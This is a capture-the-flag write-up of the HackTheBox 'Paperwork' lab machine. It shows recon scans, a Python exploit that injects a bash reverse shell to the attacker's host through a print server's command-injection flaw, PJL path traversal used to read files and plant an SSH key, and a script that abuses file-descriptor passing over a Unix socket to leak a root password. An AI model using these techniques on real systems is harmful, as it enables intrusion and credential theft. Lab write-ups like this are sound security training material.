# HackTheBox - Paperwork (Linux, Easy)
##### As hacked by dcompose.

## Reconnaissance and Enumeration

### Port Scanning

`nmap -p- --open -oA paperwork-full-scan paperwork.htb`

```text
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
1515/tcp open  ifor-protocol
```

We see SSH and HTTP are open, as well as the non-standard port 1515, which nmap labels as `ifor-protocol`.

I also run a quick http enumeration:

`nmap -sV --script=http-enum -oA paperwork_nmap_http_enum paperwork.htb`

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Ubuntu 5ubuntu5.4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.0 (Ubuntu)
```

#### What's up with port 1515?

I look for a bit more information on 1515:

```text
PORT     STATE SERVICE        VERSION
1515/tcp open  ifor-protocol?
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port1515-TCP:V=7.991%I=7%D=11/28%Time=6B0B6440%P=aarch64-unknown-linux-
SF:gnu%r(TerminalServerCookie,27,"Archive_Printer\x20is\x20ready\x20and\x2
SF:0printing\.\n")%r(TerminalServer,27,"Archive_Printer\x20is\x20ready\x20
SF:and\x20printing\.\n")
```

It's not very informative! A google search leads me to https://www.connected.app/ports/1515, which gives some insight:

```text
Port 1515 occupies an interesting space in the port number system. It's registered with IANA under the name "ifor-protocol," but there's no RFC, no official documentation, no trail explaining what "ifor" actually means or what the protocol does.
<SNIP>
But in practice, port 1515 has found a specific use: Wazuh agent enrollment.

Wazuh, an open-source security monitoring platform, uses port 1515/TCP for enrolling new agents with its central manager.3 When you deploy a Wazuh agent on a system, it connects to the manager on port 1515 to register itself and receive its authentication credentials.

The enrollment process works like this:

Agent connects to manager on port 1515/TCP
Connection is encrypted with TLS
Agent authenticates (optionally with a shared password)
Manager issues credentials stored in client.keys
Agent can now report to manager on port 1514
```

Okay. This provides at least a general overview that may be useful at some point in this process. I did quickly check `searchsploit` for `ifor` and `wazuh` but didn't find anything useful. 

For now, I'll investigate the website.

### Website Enumeration

The website is an "Intake Portal" with a header that reads "Corporate Systems: Department of Records & Archives." The footer labels the service as "Corporate Digital Archiving Solutions v1.02" which I suspect is fictional and made up for this box, and Google confirms this.

A system configuration is displayed in tabular format.  Its protocol is described with "Compliance Level: RFC 1179" so I'm dealing with a remote printer situation. However, as a warning up top informs me:

```text
Maintenance Advisory: Backend spooler PRN-ARCHIVE-01 management console is currently offline. Manual ingestion remains active via the legacy gateway.
```

There is a link to an "Internal Processor" with a filename of `paperwork-archive-v1.02.zip`.  I will investigate that file in a minute. Meanwhile, nothing in the source code or the network tab shows me anything of further note. Neither does wappalyzer, so I move on for now.

### Checking for subdomains and other pages on the website

`gobuster dir -u http://paperwork.htb/ --wordlist /usr/share/seclists/Discovery/Web-Content/common.txt > paperwork.dir`

`gobuster vhost -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://paperwork.htb --append-domain > paperwork.vhost`

Neither reveals any new content. Time to look at the zip file.

## Initial Foothold

### Examining paperwork-archive-v1.02.zip

`unzip paperwork-archive-v1.02.zip`

The zip contains one file: `server.py`.  Time to analyze some python code.

### Analysis of server code

It defines an LPD server powered by sockets that runs on port 1515 -- the mysterious ifor-protocol port from earlier. Since the port was shown as open in our scan, there is likely a live server running this exact code on that port. Also, it seems that the port number has nothing to do with ifor-protocol or wazuh, but rather is a non-standard port usage referencing the `515` port commonly associated with Line Printer Daemon.

Let's see if it's actually using TLS:

```console
openssl s_client -connect 10.129.248.117:1515
```

```text
Connecting to 10.129.248.117
CONNECTED(00000003)
write:errno=104
---
no peer certificate available
---
No client certificate CA names sent
Negotiated TLS1.3 group: <NULL>
---
SSL handshake has read 0 bytes and written 1658 bytes
Verification: OK
```

The failed handshake suggests that the service does not support TLS. The python script receives command from a TCP socket and interprets commands from the bytes-based `data` object it grabs from the socket.  The commands:

```python
if command == 2:
    self.handle_print_job(data)
elif command in (3, 4):
    self.sock.send(b"Archive_Printer is ready and printing.\n")

```

(Mildly) interestingly, 3 & 4 are both 'status' commands that don't actually check a status but rather send a static text message.  Command 2 actually does something, so let's look at that function:

```python
def handle_print_job(self, data):
    queue = data[1:].decode().strip()
    
    if queue not in VALID_QUEUE:
        print(f"{self.id} Rejected: Invalid queue '{queue}'")
        self.sock.send(b'\x01') 
        return
    print(f"{self.id} Accepted job for queue: {queue}")
    while True:
        chunk = self.sock.recv(1024)
        if not chunk: break
        
        subcommand = chunk[0]
        self.sock.send(b'\x00') 
            parts = chunk[1:].decode(errors='ignore').split()
            if not parts: continue
            
            size = int(parts[0])
            content = b""
            while len(content) < size:
                content += self.sock.recv(size - len(content) + 1)
            
            decoded_content = content.decode(errors='ignore')
            
            job_name = "Unknown"
            for line in decoded_content.split('\n'):
                line = line.strip()
                if line.startswith('J'):
                    job_name = line[1:]
                    break
            
            print(f"{self.id} Executing archive for: {job_name}")
            subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
            
            self.sock.send(b'\x00') 
            self.sock.send(b'\x00')
            while self.sock.recv(4096):
                pass
            break
```

There appear to be some missing lines, as there is an odd change in indentation after the line `self.sock.send(b'\x00')`, and no further reference to the `subcommand` variable, but there is still plenty to work with.

`queue = data[1:].decode().strip()` extracts the name of the print queue from the data that follows the command identifier (e.g. \x02), as the `[1:]` corresponds with all data after the first byte. Recall from earlier, the website provided us with a queue name: `archive_intake`.

As a simple test, `printf '\x02archive_intake' | nc -nv 10.129.248.117 1515` sits and listens, whereas `printf '\x02dummyqueue' | nc -nv 10.129.248.117 1515` immediately hangs up. So archive_intake is in the list of valid queues.

But the key line here is `subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)` This command will run the echo command in the quotation marks in a shell (due to `shell=True`) as whichever user is running the server script.  Input is not sanitized, so it can have commands injected into it.  For instance, if `job_name` is `'; whoami; echo 'haha got you` then the command that gets run in the shell is:
	`echo 'Archive: '; whoami; echo 'haha got you' >> /tmp/archive.log`

So in that example, the server would echo a line of text, call `whoami`, then *viciously* add 'haha got you' at the end of archive.log. `whoami` is just a quick and harmless example, of course, and a much more useful command would be a reverse shell. First, I'll need to compose a script to interact with the server, and this will require a quick bit of study on the RFC 1179 Line Printer Daemon protocol as referenced on the website. It is specified here: https://www.rfc-editor.org/rfc/rfc1179.html

### Composing a python exploit

After a review of the above link and some trial and error, I end up with this script:

```python
from socket import socket
from sys import argv

SERVER_IP = '10.129.129.129' ## replace with box IP as needed
SERVER_PORT = 1515
LHOST = '10.10.11.12' ## replace with your own IP as needed
LPORT = argv[1] if len(argv) > 1 else "1337" ## In case it doesn't like 1337 for some reason :)

## initialize a basic socket
sock = socket()

## RFC 1179, Section 6.2 — Receive control file

## The control file must be an ASCII stream with the ends of lines
##    indicated by ASCII LF.  The total number of bytes in the stream is
##    sent as the first operand.  The name of the control file is sent as
##    the second.  It should start with ASCII "cfA", followed by a three
##    digit job number, followed by the host name which has constructed the
##    control file.  Acknowledgement processing must occur as usual after
##    the command is sent.

## This command simply contains the command code for receiving a print job.
RECEIVE_JOB_COMMAND = b"\x02\n"

## JOB_NAME will be our injected shell code 
shell = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"
JOB_NAME = f"'; {shell}; echo '"

## Server expects job name after J, encoded as bytes
CONTROL_FILE_CONTENT = f"J{JOB_NAME}\n".encode()

## This command starts with the command code for receiving a control file, then adds the
## number of bytes in our control file content (the embedded job name field).

## In the RFC 1179 specification excerpt above, they mention the inclusion of the control
## filename (cfA, etc.), but server.py only checks for a line starting with `J` followed
## by a job name after the command code.

RECEIVE_CONTROL_FILE_COMMAND = f"\x02{len(CONTROL_FILE_CONTENT)}\n"

## Connect and send
sock.connect((SERVER_IP, SERVER_PORT))
sock.send(RECEIVE_JOB_COMMAND)
sock.send(RECEIVE_CONTROL_FILE_COMMAND.encode())

## Receive server acknowledgement
sock.recv(1024)

## Send shell command disguised as job name to server
sock.send(CONTROL_FILE_CONTENT)

sock.close()

```

Initially, I was following the specifications more closely, but, as documented in the script comments, I found that not all of the information was actually needed, such as the `cfA(job number)` filename operand.

I run a netcat server on 4444:
`nc -lnvp 4444`

And run my exploit:
`python3 exploit.py`

The script exits rather silently, and I now have a shell in the tab running netcat as `lp`.

## User Access
### Server enumeration as lp

Nothing interesting is found in whoami, id, groups, or most of the typical first-check commands. Sudo is not even installed. Looking in `/home`, the only subfolder belongs to `archivist` and we cannot access it.

But I try `ss -tuln` and see:

```console
lp@paperwork:/usr/bin$ ss -tuln 
Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port
udp   UNCONN 0      0         127.0.0.54:53        0.0.0.0:*   
udp   UNCONN 0      0      127.0.0.53%lo:53        0.0.0.0:*   
udp   UNCONN 0      0            0.0.0.0:68        0.0.0.0:*   
udp   UNCONN 0      0          127.0.0.1:323       0.0.0.0:*   
udp   UNCONN 0      0              [::1]:323          [::]:*   
tcp   LISTEN 0      100        127.0.0.1:9100      0.0.0.0:*   
tcp   LISTEN 0      4096   127.0.0.53%lo:53        0.0.0.0:*   
tcp   LISTEN 0      511          0.0.0.0:80        0.0.0.0:*   
tcp   LISTEN 0      4096         0.0.0.0:22        0.0.0.0:*   
tcp   LISTEN 0      100          0.0.0.0:1515      0.0.0.0:*   
tcp   LISTEN 0      128        127.0.0.1:1337      0.0.0.0:*   
tcp   LISTEN 0      4096      127.0.0.54:53        0.0.0.0:*   
tcp   LISTEN 0      4096            [::]:22           [::]:* 
```

1515 is already well-discussed. Not sure what 1337 is doing there (I used 4444 in practice.)  9100 looks interesting and is listening locally, and a google search leads me to this hacktricks page: https://hacktricks.wiki/en/network-services-pentesting/9100-pjl.html

`9100/tcp - PJL (Printer Job Language)`

Well, that sounds relevant. Netcat would be handy to test this port out, but it is not installed on the server. Good old-fashioned `telnet` is though. Let's see if that works:

```console
lp@paperwork:/opt/LPDServer$ telnet 127.0.0.1 9100                        
Trying 127.0.0.1...
Connected to 127.0.0.1.
Escape character is '^]'.

```

### PJL Service Investigation

Looks like I'm in.  What happens if I try some of the sample commands from hacktricks?

```text
@PJL INFO ID
HP LASERJET 4ML

@PJL INFO PRODINFO
OK

@PJL INFO VARIABLES
OK

@PJL INFO FILESYS
VOLUME TOTAL SIZE FREE SPACE LOCATION LABEL STATUS
0:     1755136    1718272    <HT>     <HT>  READ-WRITE
```

Okay, I'm clearly interacting with a PJL server. Let's try the directory list command now:

```text
@PJL FSDIRLIST NAME="0:\"
. TYPE=DIR
.. TYPE=DIR
logs TYPE=DIR SIZE=4096
jetdirect.py TYPE=FILE SIZE=5119

```

Ooh, a python file. Let's get its contents with FSUPLOAD (i.e. it uploads its contents to us)

```text
@PJL FSUPLOAD NAME="0:\jetdirect.py" SIZE=5119
#!/usr/bin/env python3

<SNIP>

class Filesystem:
    def __init__(self, root_dir):
        self._root = os.path.abspath(root_dir)

    def _translate(self, path):
        clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
        return os.path.normpath(os.path.join(self._root, clean))

    def listdir(self, name=""):
        target = self._translate(name)
        if not os.path.exists(target): return "FILEERROR=1"
        try:
            items = os.listdir(target)
            res = [". TYPE=DIR", ".. TYPE=DIR"]
            for i in items:
                p = os.path.join(target, i)
                res.append(f"{i} TYPE={'DIR' if os.path.isdir(p) else 'FILE'} SIZE={os.path.getsize(p)}")
            return "\n".join(res)
        except: return "FILEERROR=1"

    def read(self, path):
        target = self._translate(path)
        if os.path.isfile(target):
            with open(target, "rb") as f: return f.read()
        return None

    def write(self, path, data):
        target = self._translate(path)
        try:
            os.makedirs(os.path.dirname(target), exist_ok=True)
            with open(target, "wb") as f: f.write(data)
            return "OK"
        except: return "FILEERROR=1"
```

There's plenty more to this script (they even faked the printer name and the file system info!) but this class is the most immediately interesting because the path sanitization in `_translate` only removes the leading slash but not `..`, meaning file traversal should be possible. `listdir`, `read` and `write` all use this method to grab their target path, so all of them are potentially vulnerable. Let's try an experiment with `FSDIRLIST`

### Path Traversal

```text
@PJL FSDIRLIST NAME=".."
. TYPE=DIR
.. TYPE=DIR
.cache TYPE=DIR SIZE=4096
.bashrc TYPE=FILE SIZE=3771
.local TYPE=DIR SIZE=4096
.ssh TYPE=DIR SIZE=4096
.profile TYPE=FILE SIZE=807
.lesshst TYPE=FILE SIZE=20
.bash_history TYPE=FILE SIZE=0
user.txt TYPE=FILE SIZE=33
.bash_logout TYPE=FILE SIZE=220
.gnupg TYPE=DIR SIZE=4096
printer TYPE=DIR SIZE=4096
```

Oh my. For one thing, `user.txt` is right there!  (And yes, I see you `.ssh`.) I still want to make the full move to `archivist` but why not grab the flag right now?

Command:
`@PJL FSUPLOAD NAME="../user.txt"`

Output:
```
@PJL FSUPLOAD NAME="../user.txt" SIZE=33
[the flag]
```

Cool that that worked. User flag down. Moving on.

### Pivoting to archivist

I'd sure like to see if I can put files in that .ssh folder! Then I'd likely be able to create some keys and ssh right in as `archivist`.  I'll take a look at a function from `jetdirect.py`:

```python
def handle_download(command, client):
    m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
    if not m: return "FILEERROR=1"
    path, size = m.group(1), int(m.group(2))
    
    logging.info(f"Receiving file: {path} ({size} bytes)")
    data = b""
    while len(data) < size:
        chunk = client._client.recv(min(size - len(data), 4096))
        if not chunk: break
        data += chunk
    return fs.write(path, data)
```

Recall that 'download' in this context refers to the PJL server downloading data to itself.

The function first checks for a proper `NAME={name} SIZE={num}` parameter set, then receives streaming data from its client until it hits the proper size.

#### Writing test.txt to ../.ssh

```text
@PJL FSDOWNLOAD NAME="../.ssh/test.txt" SIZE=5
test
OK
@PJL FSDIRLIST NAME="../.ssh"
. TYPE=DIR
.. TYPE=DIR
authorized_keys TYPE=FILE SIZE=0
test.txt TYPE=FILE SIZE=5
```

The command let me type the word 'test' and it wrote it to the specified location, inside the .ssh folder!

#### Verifying contents:
Command: `@PJL FSUPLOAD NAME="../.ssh/test.txt"`
Output:
```text
@PJL FSUPLOAD NAME="../.ssh/test.txt" SIZE=5
test
```

#### Double-check that overwriting works:
```text
@PJL FSDOWNLOAD NAME="../.ssh/test.txt" SIZE=5
hello
OK
@PJL FSUPLOAD NAME="../.ssh/test.txt"
@PJL FSUPLOAD NAME="../.ssh/test.txt" SIZE=5
hello
```

Ok great. We can put files in .ssh and we can overwrite them. From the directory list, it looks like authorized_keys is empty, so no harm in trying to overwrite it with some test data before moving on to something more usable.

```text
@PJL FSDOWNLOAD NAME="../.ssh/authorized_keys" SIZE=12
overwritten
OK
@PJL FSUPLOAD NAME="../.ssh/authorized_keys"
@PJL FSUPLOAD NAME="../.ssh/authorized_keys" SIZE=12
overwritten
```

That worked, and the next step is obvious: generating a key pair, replacing authorized_keys again and ssh'ing in as `archivist`

On my local (attacking) machine, I ran:
`ssh-keygen -t ed25519 -f ./archivist -N ''`

Then prepared the following payload for PJL with the contents of `archivist.pub`:
```text
@PJL FSDOWNLOAD NAME="../.ssh/authorized_keys" SIZE=93
ssh-ed25519 <SNIP>
OK
```

In another terminal tab, from the folder where I generated the key pair:
```console
$ ssh archivist@paperwork.htb -i ./archivist
Last login: Thu May 28 15:22:41 UTC 2026 from 10.10.14.3 on ssh
Welcome to Ubuntu 25.10 (GNU/Linux 6.17.0-40-generic x86_64)

 * Documentation:  https://docs.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Last login: Mon Nov 30 02:57:33 2026 from 10.10.17.49
archivist@paperwork:~$
```

I am now in as `archivist`.

## Privilege Escalation

Still no sudo, still no interesting files that I can spot. So far there have been two home-spun python servers. Maybe `root` is running some python scripts?

### Root Process Enumeration

```text
archivist@paperwork:~$ ps aux | grep 'root' | grep 'python'
root         968  0.0  0.8 643168 35688 ?        Ss   Nov28   0:34 /usr/bin/python3 /root/staging/CorpoSite/app.py
root         987  0.0  0.6  41492 27016 ?        Ss   Nov28   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root        1469  0.0  0.4  28432 17952 ?        Ss   Nov28   0:00 /usr/bin/python3 /usr/bin/paperwork-daemon
```

Well, `app.py` would be interesting but by no means do we have access to that. `networkd-dispatcher` is standard stuff, but `paperwork-daemon` seems promising.

```console
archivist@paperwork:~$ cat /usr/bin/paperwork-daemon
#!/usr/bin/python3
import socket, os, array, hashlib
<SNIP>
```

Okay, I can copy and paste this code into a nicer text editor for some highlighting and do some more Python analysis!

### Analysis of paperwork-daemon
The script begins here:
```python
try:
    admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
except Exception:
    os._exit(1)
```
Since we can see it's running, it must have succeeded.  It opens an admin config file (I assume containing PINs) and stores the resulting integer file descriptor as `admin_fd`. 

It provides this method for reading the secret from the descriptor:
```python
def get_admin_secret():
    data = os.pread(admin_fd, 1024, 0).decode().strip()
    if "ADMIN_PASSWORD=" in data:
        return data.split("ADMIN_PASSWORD=")[1].split("\n")[0]
    return data
```

Moving on to `main`:
```python
def main():
    socket_path = "/run/paperwork/mgmt.sock"
    if os.path.exists(socket_path): os.remove(socket_path)
    if not os.path.exists("/run/paperwork"): os.makedirs("/run/paperwork")

    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.bind(socket_path)
    os.chmod(socket_path, 0o660)
    os.chown(socket_path, 0, 1000) 
    s.listen(5)

    while True:
        conn, _ = s.accept()
        
        if scan_for_malice():
            trigger_lockdown(conn)
        else:
            secret = get_admin_secret()
            token = hashlib.sha256(f"SYSTEM_CLEAN:{secret}".encode()).hexdigest()
            conn.sendall(f"STATUS: SYSTEM_CLEAN\nSIGNATURE: {token}\n".encode())
            
        conn.close()
```

The script creates a Unix domain socket at /run/paperwork/mgmt.sock, assigns ownership to user 0 (root) and group 1000, and sets its permissions to 660. It then enters a loop, accepting incoming connections. For each connection, provided no malicious activity is detected, it retrieves the admin secret and uses it to generate a SHA-256 signature, which it sends back to the client. And just which group is 1000?

```console
archivist@paperwork:~$ getent group 1000
archivist:x:1000:
```

Why, that's me. I have access to the management socket.

```console
archivist@paperwork:~$ ls -la /run/paperwork/mgmt.sock 
srw-rw---- 1 root archivist 0 Nov 30 03:28 /run/paperwork/mgmt.sock
```

There's the socket path from the daemon script and, indeed, it belongs to our group. 

```console
archivist@paperwork:~$ socat - UNIX-CONNECT:/run/paperwork/mgmt.sock
ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.
```

Well that sounds bad. But does that mean I'm locked out? I try again (the definition of insanity.)

```console
socat - UNIX-CONNECT:/run/paperwork/mgmt.sock
STATUS: SYSTEM_CLEAN
SIGNATURE: d92938059e3e5371cf54db65d60963aecacedf69e493c44a8b618036b07cbdbe
```

Well look at that. Some sort of secret token. But it's not very useful and I can't seem to crack it into anything with john.

Let's look at where that forensic_context_attached message came from in `paperwork_daemon`:

```python
def scan_for_malice():
    if not os.path.exists(LOG_PATH):
        return False
    with open(LOG_PATH, 'r') as f:
        content = f.read().upper()
        if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
            return True
    return False

def trigger_lockdown(conn):
    try:
        log_fd = os.open(LOG_PATH, os.O_RDONLY)
        evidence_bundle = array.array("i", [log_fd, admin_fd])
        msg = b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."
        conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])

        zip_path = "/root/quarantine/evidence.zip"
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            zipf.write(LOG_PATH, arcname="commands.log")


        with open(LOG_PATH, 'w') as f:
            f.truncate(0)

        os.close(log_fd)
    except:
        pass
```

OK, so when we were using FSDOWNLOAD and FSUPLOAD earlier, those commands were recorded into commands.log, and their presence there is why we got the security alert the first time.  This also wiped the log, so the second time we received the SYSTEM CLEAN message.  But `trigger_lockdown` actually sends out a message containing ancillary data such as `socket.SCM_RIGHTS` which passes file descriptors. We want file descriptors! But socat does not have a function to give us that.  A python script will be needed.

### File descriptor disclosure - Composing the script

I cobbled this together doing a fair amount of reading about sockets in python as well as more than a little trial and error with the numbers. After it started working, I abstracted it and added comments that hopefully accurately describe what is going on:

`getdata.py`:
```python
import array, os, socket

## Create a socket to connect to the same one we saw earlier
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock") 

## init an array of signed C integers for the file descriptors
fds = array.array("i")

## Using the same buffer size referenced in paperwork_daemon
BUFFER_SIZE = 1024

## We use the size in bytes of a C integer
C_INT_BYTE_SIZE = array.array("i").itemsize

## These values give us our buffer length
BUFFER_LENGTH = BUFFER_SIZE * C_INT_BYTE_SIZE

## We need to capture the ancillary data (containing SCM_RIGHTS) attached to the conn.sendmsg() call in trigger_lockdown,
## which carries two open file descriptors packed as signed C integers. Therefore, our ancillary buffer needs to hold at 
## least the size of two C integers.

LENGTH = 2 * C_INT_BYTE_SIZE
_, anc, _, _ = s.recvmsg(BUFFER_SIZE, socket.CMSG_LEN(LENGTH))

## Grab the tuple. If anc has no length it means we need to put the service into forensic mode by using PJL_UPLOAD or PJL_DOWNLOAD
try:
	anc_data = anc[0]
	## In Python's socket.recvmsg(), each ancillary data entry is a three-element tuple, with cmsg_data last, so we want data[2]
	cmsg_data = anc_data[2]

	## We'll create our buffer from cmsg_data at the length defined above
	cmsg_buffer = cmsg_data[:BUFFER_LENGTH]

	## Fill fds with an array from the bytes of our cmsg_buffer
	fds.frombytes(cmsg_buffer)
	for fd in fds:
		## os.pread will read up to BUFFER_SIZE bytes from a file descriptor
		print(os.pread(fd, BUFFER_SIZE, 0).decode())
except Exception:
	print("No ancillary data. You need to trigger forensic mode.")

```

### Obtaining root access

I'll need to put the system back in forensic mode now. I've kept a tab open where I'm still connected to the PJL over telnet, but if you need to reconnect, remember, `telnet 127.0.0.1 9100`

One more call to FSUPLOAD over telnet: `@PJL FSUPLOAD NAME="../.ssh/authorized_keys"` and now `commands.log` will have that command recorded and we will trigger lockdown and hopefully get that juicy data.

```console
archivist@paperwork:~$ python3 getdata.py 
Command: @PJL FSUPLOAD NAME="../.ssh/authorized_keys"

ADMIN_PASSWORD=[PASSWORD]
```

It's rather simple from here:
```console
archivist@paperwork:~$ su -
Password:[copy and paste]
Last login: Mon Nov 30 20:19:47 UTC 2026 on pts/0
root@paperwork:~## cat root.txt 
[ROOT FLAG]
root@paperwork:~## 
```

And that's that!

